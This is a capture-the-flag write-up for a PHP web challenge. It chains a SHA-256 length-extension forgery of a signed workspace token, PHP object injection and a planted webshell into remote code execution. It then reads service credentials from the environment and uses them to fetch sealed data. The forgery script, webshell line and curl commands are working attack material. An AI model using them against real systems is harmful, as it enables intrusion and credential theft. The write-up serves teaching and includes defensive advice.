# Save State — a length-extendable MAC into PHP object injection and RCE

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | The Final Broadcast |
| **Category** | Web Exploitation (WX) |
| **Difficulty** | Expert · 340 pts |
| **Target** | `10.0.149.165:8080` — StateVault (PHP 8.2.34, nginx → PHP-FPM) |
| **Flag** | `FLAG{74db14d69a32f790c2f3c93e9b2b30a7}` |

**Print edition:** [`pdf/save-state.pdf`](../pdf/save-state.pdf)


## TL;DR

StateVault is a continuity console that saves an operator's "workspace" as a signed `sv1` state
token. The signature is not an HMAC — it is `sha256(WORKSPACE_SECRET . payload)`, a prefix MAC with a
32-byte secret, which is length-extendable. A SHA-256 length-extension attack forges a token
carrying an arbitrary PHP object graph; the `WorkspaceState::__destruct()` → `PlanRenderer::flush()`
gadget turns that into `file_put_contents($cachePath, $markup)`. Writing a PHP webshell into the
docroot gives `www-data` RCE, and the console's own records-service credential then returns the
sealed marker that operators are never meant to see.

## The brief

> StateVault keeps the Nullarbor Freight Union running when things go wrong: it is the
> operations-continuity console where operators track consignments and continuity incidents, consult
> continuity records held by an internal records service, and save and restore a portable "workspace"
> of their working context. You have an ordinary operator account on StateVault. Recover the sealed
> Operations Continuity Marker for record cr-2001. Its material is never shown in the console, and
> operators cannot reach the records service directly — so you will have to get there another way.

**Flag format:** `FLAG{32hexcharacters}` · **Skills:** Web Exploitation (WX)

## What we were looking at

| Item | Detail |
|---|---|
| Target | `http://10.0.149.165:8080` |
| Service | StateVault console (PHP 8.2.34, nginx → PHP-FPM) with an internal `records-svc` |
| Supplied artefacts | none — no source, no handout |
| Credentials | operator `j.okafor` / `Transit#2291` |

In the story this is the Nullarbor Freight Union's continuity console, and the goal is a single
sealed marker for one record, `cr-2001`. The brief's key phrase — "get there another way" — framed
the challenge: we would not be defeating the sealed-record check, but the trust boundary around it.

## Attack chain at a glance

```text
 [1] sv1 workspace token   base64url("v=sv1&ws=" + b64(serialize($state))
      │                     + "&owner=…") + "." + 64 hex signature
      │  signature = sha256(WORKSPACE_SECRET . payload)   ← prefix MAC, not HMAC
      ▼
 [2] Length extension      append "&ws=<evil serialized state>", padding percent-encoded
      │  parser keeps the LAST duplicate key → the signed "&owner=j.okafor" still passes
      ▼
 [3] PHP gadget            WorkspaceState::__destruct() → PlanRenderer::flush()
      │  = file_put_contents($cachePath, $markup)  ← arbitrary write
      ▼
 [4] www-data shell        /var/www/public/sv_shell.php  →  ?c=id
      ├─▶ env: RECORDS_SVC_URL + RECORDS_SVC_TOKEN
      ▼
 [5] records service       GET /records/cr-2001/material  (sealed record body)
      └─▶ FLAG{74db14d69a32f790c2f3c93e9b2b30a7}
```

## Reconnaissance

1. Port scan and login.

```bash
$ nmap -p- 10.0.149.165
8080/tcp open  http  (nginx → PHP-FPM, X-Powered-By: PHP/8.2.34)
```

**Read:** a single HTTP service, no source exposed; `/.env` and `/.git` are nginx-denied (403).

2. Log in with the supplied operator account and map the routes: `/dashboard`, `/consignments`,
`/incidents`, `/records`, `/records/<id>`, `/records/<id>/attachment?doc=…`, `/workspace`,
`/workspace/save`, `/workspace/restore`, `/api/consignments`.

3. Inspect the records surface. `/records` lists only six open records; `cr-2001` renders a
"Restricted record … sealed" page. The attachment proxy is a global document store keyed by `doc`
name and `basename()`-guarded — no traversal, no SSRF. So the sealed material cannot be read through
the normal console paths.

4. Mint a workspace token and decode it.

```text
base64url("v=sv1&ws=" + b64(serialize($state)) + "&owner=j.okafor") + "." + <64 hex>
```

The serialized state contains a `PlanRenderer` (`cachePath`, `markup`) inside user state:

```text
O:25:"App\Domain\WorkspaceState":6:{
  s:7:"preview";O:23:"App\Domain\PlanRenderer":2:{
      s:9:"cachePath";s:39:"/var/www/storage/previews/j.okafor.html";
      s:6:"markup";s:…:"<section class="plan-preview">…";}
  s:5:"owner";s:8:"j.okafor";
  …}
```

**Read:** the token is a signed PHP `serialize()` blob whose classes include a file-write gadget —
`PlanRenderer` holds a path and markup. Everything pointed at forgery; the only question was how the
signature was computed.

## The investigation

### Hypothesis 1 — it's an HMAC over the raw token string

We tried changing `owner`, adding parameters, and reordering fields; every mutation produced the
same "signature is invalid" error. But *adding base64 padding* to the payload still verified. That
proved the signature is computed over the **decoded payload bytes**, and the unusual `(v1, ws,
owner)` layout plus a plain 64-hex tag is the classic shape of `sha256(secret ‖ data)` — the same
broken-MAC pattern this campaign used elsewhere.

### Hypothesis 2 — the MAC is length-extendable and the secret length is discoverable

SHA-256's Merkle–Damgård construction lets anyone compute `sha256(secret ‖ payload ‖ glue_padding ‖
append)` from the token's own signature, without the secret. A length-extension token that appends a
semantically inert `&probe1=1` only verifies when the assumed secret length is correct — turning the
MAC verifier into an oracle for the secret length. Exactly one of L = 0…64 produced
"Workspace restored.": **L = 32**.

### Hypothesis 3 — the destination of the file-write gadget must be found empirically

The `PlanRenderer::flush()` gadget writes `markup` to `cachePath`, so the exploit is only as good as
the path we point it at. The obvious guess for a PHP-FPM docroot — `/var/www/html` — was not
guaranteed, so we wrote marker files with the same gadget to a handful of candidate roots and fetched
each one; only `/var/www/public` answered `200` with our marker. That empirical confirmation is what
allowed the same gadget to install the webshell, and it is the difference between "the gadget fires"
and "the gadget is observable from outside". The console's environment then supplied the final link:
the records-service URL and token live in the process environment, which the shell reads directly.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| Mutating `owner` / reordering / adding fields to the token | "signature is invalid" every time | the signature covers the decoded payload bytes, not the presentation string |
| Treating the seal as HMAC and brute-forcing the key | nothing verified | the MAC is `sha256(key ‖ data)`, a prefix MAC, not HMAC |
| Reading `cr-2001` through the console or the `doc` attachment proxy | sealed page; proxy is `basename()`-guarded | the normal operator surface can never reach the sealed material |
| Fetching `/.env` / `/.git` | 403 | no config or source leaked through nginx |

The pattern: the console's own controls were all sound. The failure chain kept pointing at the one
thing the application *handed us* — a signed blob whose signature scheme was weaker than the parser
that consumed it.

## The breakthrough

`hash('sha256', $secret . $data)` is not a MAC — it is a length-extendable checksum. The parser also
keeps the **last** value for a repeated key, so an appended `&ws=<attacker payload>` overrides the
signed `ws` while the signed `&owner=j.okafor` still satisfies the owner/session check. Together with
`unserialize(..., allowed_classes)` still permitting the app's own classes — whose destructor chain
is a raw `file_put_contents($this->cachePath, $this->markup)` — the forgery converts deserialization
into a webroot webshell. The three defects are individually small and, together, perfectly
complementary: the MAC lets us append, the parser lets the append win, and the destructor turns the
appended bytes into a file write.

## Exploitation

### Step 1 — confirm the prefix MAC and find the secret length

Take any minted token `P.S` (P = decoded payload bytes, S = hex signature). For each candidate `L`,
compute the SHA-256 continuation `sha256_extend(S, L + len(P), b"&probe1=1")`, submit
`b64(P ‖ sha256_padding(L+len(P)) ‖ "&probe1=1") + "." + ext`, and watch the restore alert. Only
L = 32 yields `Workspace restored.`

```text
LEN WORKS: 32
```

### Step 2 — forge a token whose payload carries the file-write gadget

```python
renderer = PlanRenderer(cachePath="/var/www/public/sv_shell.php",
                        markup="<?php system($_GET['c']); ?>")
state    = WorkspaceState(preview=renderer, owner="j.okafor", …)
append   = b"&ws=" + base64.b64encode(php_serialize(state))
ext      = P + sha256_padding(32 + len(P)) + append
token    = base64url(ext) + "." + sha256_extend(S, 32 + len(P), append)
```

POST it to `/workspace/restore`:

```text
restore: [('ok', 'Workspace restored.')]
GET /sv_shell.php?c=id  ->  uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The docroot was identified empirically: writing probe files with the same gadget and fetching them,
only `/var/www/public` answered `200` (`PROOF123-/var/www/public`).

### Step 3 — read the console's environment and call the records service

```text
APP_ENV=production
DB_HOST=records-db  DB_NAME=statevault  DB_USER=statevault_app
RECORDS_SVC_URL=http://records-svc:9000
RECORDS_SVC_TOKEN=rsvc-…
WORKSPACE_SECRET=ws-…
```

The console relays records with the shared service credential; operators are just filtered by
`include_sealed=0`. Directly from the RCE shell:

```bash
curl -s -H "X-Records-Token: $RECORDS_SVC_TOKEN" \
     "http://records-svc:9000/records/cr-2001?include_sealed=1"
# {"record":{"id":"cr-2001","title":"Operations Continuity Marker", …,
#            "sealed":true,"body":"sealed — retrieve via continuity material endpoint"}}

curl -s -H "X-Records-Token: $RECORDS_SVC_TOKEN" \
     "http://records-svc:9000/records/cr-2001/material"
# {"id":"cr-2001","material":"FLAG{74db14d69a32f790c2f3c93e9b2b30a7}"}
```

### Step 4 — clean up

The same file-write gadget dropped a one-shot PHP script that deleted the webshell and every probe
file (`@unlink(__FILE__)` on visit), leaving `/var/www/public` as found.

## Capturing the flag

```text
FLAG{74db14d69a32f790c2f3c93e9b2b30a7}
```

Validation: the value came from the records service's own `material` endpoint for `cr-2001`, matched
the brief's 32-hex format, and was readable only with the service token recovered from the console's
environment — the "another way" the brief pointed at.

## How we solved it — reasoning

1. **Fingerprint the state token, not just the app.** Decoding the token showed a PHP `serialize()`
   blob with a `PlanRenderer` (`cachePath`, `markup`) inside user state — a deliberate file-write
   gadget. Everything pointed at forgery.
2. **Probe the MAC, do not assume HMAC.** Mutating fields broke the signature, but base64 padding
   still verified — proof the MAC covers the decoded bytes. The `(v1, ws, owner)` layout and plain
   64-hex tag matched the campaign's known `sha256(secret ‖ data)` pattern.
3. **Turn the MAC into an oracle for the secret length.** A length-extension token appending an inert
   `&probe1=1` verifies only at the correct secret length; exactly one of L = 0…64 worked (32).
4. **Abuse the parser's duplicate-key rule.** The parser keeps the last value, so the appended `&ws=…`
   overrides the signed `ws` while the signed `&owner=j.okafor` still passes the owner check.
5. **Convert object injection into filesystem control, then locate the docroot empirically.** The
   forged `WorkspaceState` destructor calls `PlanRenderer::flush()`; `/var/www/public` answered our
   marker, so the same gadget installed a webshell — RCE as `www-data` with no further exploitation.
6. **Use the app's own trust boundary.** The console holds `RECORDS_SVC_TOKEN` and only *chooses*
   `include_sealed=0` for operators. With RCE we asked `records-svc` for
   `cr-2001?include_sealed=1`, learned the material lives at `/records/cr-2001/material`, and read it
   directly — not a bypass of the sealed check, but the service credential behind it.

The cleanest summary of this chain is that a MAC is a promise about *integrity*, and the whole
exploit is a study in what that promise does and does not buy. The signature proved the token had
not been altered — and it hadn't, in the sense the author meant. The author simply chose a signature
scheme that lets an attacker extend a valid message into another valid message, and then chose a
parser that lets the extension override the signed fields. Neither defect alone is catastrophic; the
pair, plus a magic method on a deserialisable class, is a webroot shell.

## Traps and gotchas

- **Base64 padding verifying is not a bug** — it is the tell that the MAC is over decoded payload
  bytes, so always test padding acceptance before assuming HMAC.
- **The length-extension only lands when the secret length is exact** — sweep L over a range and let
  the "Workspace restored." alert be the oracle.
- **The docroot is not `/var/www/html`** here — write probes and fetch them rather than assuming a
  path; only `/var/www/public` answered.
- **Operators never reach `records-svc` directly** — the material endpoint only answers with the
  `X-Records-Token`, which lives in the console process environment.

## Defending against this

- Use `hash_hmac('sha256', $data, $secret)` instead of `hash('sha256', $secret . $data)` — HMAC is
  not length-extendable.
- Sign a canonical, unambiguous encoding, and reject repeated keys or parse them strictly instead of
  "last one wins".
- Never pass attacker-influenced data to `unserialize()`; if a safe-class list is needed, remove
  magic methods (or use a dedicated DTO serializer) so `__destruct`/`__wakeup` cannot be driven.
- Do not grant the web application a service credential that can read sealed records; enforce
  `include_sealed` server-side at the records service, not as a client-chosen parameter.

## Appendix — forgery script (key excerpts)

```python
# decode a minted token
import base64, sys
print(base64.urlsafe_b64decode(sys.argv[1].split(".")[0] + "=="))

# length-extension sweep (secret length oracle)
#   P = decoded payload, S = hex sig
#   ext = sha256_extend(S, L+len(P), b"&probe1=1")
#   token = b64url(P + sha256_padding(L+len(P)) + b"&probe1=1") + "." + ext

# forged gadget payload (append), then restore
append = b"&ws=" + b64(serialize(WorkspaceState(preview=PlanRenderer(path, php), owner="j.okafor")))
token  = b64url(P + sha256_padding(32+len(P)) + append) + "." + sha256_extend(S, 32+len(P), append)
```

## Tags

`php`, `unserialize`, `object-injection`, `length-extension`, `broken-mac`, `sha256`, `file-write`, `rce`, `internal-service`, `docker`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance
(10.0.149.165), which expired at the end of the event; transcripts are the ones captured during the
solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
